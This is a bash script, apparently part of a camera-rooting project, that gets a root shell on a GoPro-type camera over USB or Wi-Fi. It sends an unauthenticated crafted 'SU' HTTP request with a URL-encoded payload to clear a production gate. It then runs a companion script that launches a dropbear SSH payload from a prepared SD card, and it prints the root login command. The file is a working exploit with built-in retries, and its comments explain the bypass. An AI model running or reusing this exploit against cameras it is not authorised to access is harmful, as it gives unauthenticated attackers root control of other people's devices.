#!/usr/bin/env bash
# MISSION 1 — Path A: root over the network.
#
# Clears the production gate with an unauthenticated `SU` request, then runs the
# normal `SC` root (scripts/arm.sh) which serves the dropbear payload and gives
# you a root shell over SSH. Prepare the card first with the standard installer:
#
#     ./scripts/install-card.sh /media/$USER/<CARD>        # dropbear payload
#
# then, with the camera on USB (preferred) or its Wi-Fi AP:
#
#     ./mission-1/path-a/arm-net.sh                 # auto: USB if attached, else Wi-Fi
#     ./mission-1/path-a/arm-net.sh --usb  [ip]     # force USB NCM  (default 172.23.148.51)
#     ./mission-1/path-a/arm-net.sh --wifi [ip]     # force Wi-Fi AP (default 10.5.5.9)
#     RETRIES=6 ./mission-1/path-a/arm-net.sh       # more attempts (default 4)
#
# How it works:
#   GET /gp/gpCamera?cmd=SU&p=%9C%01%00%00%00%00   -> BPsetSU -> parse_csi_state
#                                                     tag 0x9c value 0 -> clears bit 19
#   GET /gp/gpCamera?cmd=SC&p=%02                   -> RTsetSC, now un-gated -> root
#
# `SU` also *requests* a suspend, but the suspend is deferred (setSuspendState(3)
# is a no-op; the real teardown is behind an accumulated handshake an idle camera
# is not in), so the link stays up long enough to fire `SC`. The RTOS may re-assert
# the production bit; each retry re-clears it before re-trying `SC`.  Prefer USB:
# on external power the suspend path is further inhibited.
set -uo pipefail

HERE=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)
ROOT=$(cd "$HERE/../.." && pwd)
ARM="$ROOT/scripts/arm.sh"
RETRIES="${RETRIES:-4}"
[ -x "$ARM" ] || { echo "error: $ARM not found/executable" >&2; exit 2; }

MODE=auto
CAM_ARG=""
while [ $# -gt 0 ]; do
    case "$1" in
        --wifi) MODE=wifi ;;
        --usb)  MODE=usb ;;
        -h|--help) sed -n '2,33p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'; exit 0 ;;
        -*) echo "error: unknown option: $1" >&2; exit 2 ;;
        *)  CAM_ARG="$1" ;;
    esac
    shift
done

# Same GoPro-vendor-id USB detection as scripts/arm.sh, so "auto" agrees.
usb_gadget_present() {
    local d p
    for d in /sys/class/net/*; do
        [ -e "$d/device" ] || continue
        p=$(readlink -f "$d/device")
        while [ -n "$p" ] && [ "$p" != "/" ]; do
            if [ -f "$p/idVendor" ]; then
                [ "$(cat "$p/idVendor" 2>/dev/null)" = "2672" ] && return 0
                break
            fi
            p=$(dirname "$p")
        done
    done
    return 1
}

if [ "$MODE" = auto ]; then
    if usb_gadget_present; then MODE=usb; else MODE=wifi; fi
fi
if [ "$MODE" = usb ]; then
    CAM="${CAM:-${CAM_ARG:-172.23.148.51}}"
    ARM_ARGS=(--usb "$CAM")
else
    CAM="${CAM:-${CAM_ARG:-10.5.5.9}}"
    ARM_ARGS=(--wifi "$CAM")
fi

# The exact tag-0x9c / value-0 CSI record, URL-encoded (nulls survive: gpHttpServer
# reads the length from the TLV, not strlen-after-decode). BPsetSU max_len is 9.
SU_URL="http://$CAM/gp/gpCamera?cmd=SU&p=%9C%01%00%00%00%00"

clear_gate() {
    local code
    # Twice: harmless if already clear, and covers a dropped first packet.
    for _ in 1 2; do
        code=$(curl -s -m 8 -o /dev/null -w '%{http_code}' "$SU_URL" || true)
        echo "  SU -> HTTP ${code:-no-response}"
    done
}

echo "MISSION 1 Path A: mode=$MODE camera=$CAM"
echo "card must already carry the dropbear payload (scripts/install-card.sh)."
echo

for attempt in $(seq 1 "$RETRIES"); do
    echo "== attempt $attempt/$RETRIES: clear production gate, then SC =="
    clear_gate
    if "$ARM" "${ARM_ARGS[@]}"; then
        echo
        echo "root shell is up. log in with:"
        case "$MODE" in
            usb)  echo "  ssh root@$CAM" ;;
            wifi) echo "  ssh root@$CAM" ;;
        esac
        exit 0
    fi
    echo "attempt $attempt did not land root; re-clearing the gate and retrying" >&2
    sleep 2
done

echo "error: no root after $RETRIES attempts" >&2
echo "       - confirm the card was prepared with scripts/install-card.sh" >&2
echo "       - a plain HTTP 200 on SC with no :22 means the gate was still set" >&2
echo "         (RTOS re-asserted it); try more RETRIES, or use Path B (SD gpauto)" >&2
echo "       - read the card's /tmp/fuse_d/DROPBEAR_LOG.txt" >&2
exit 1
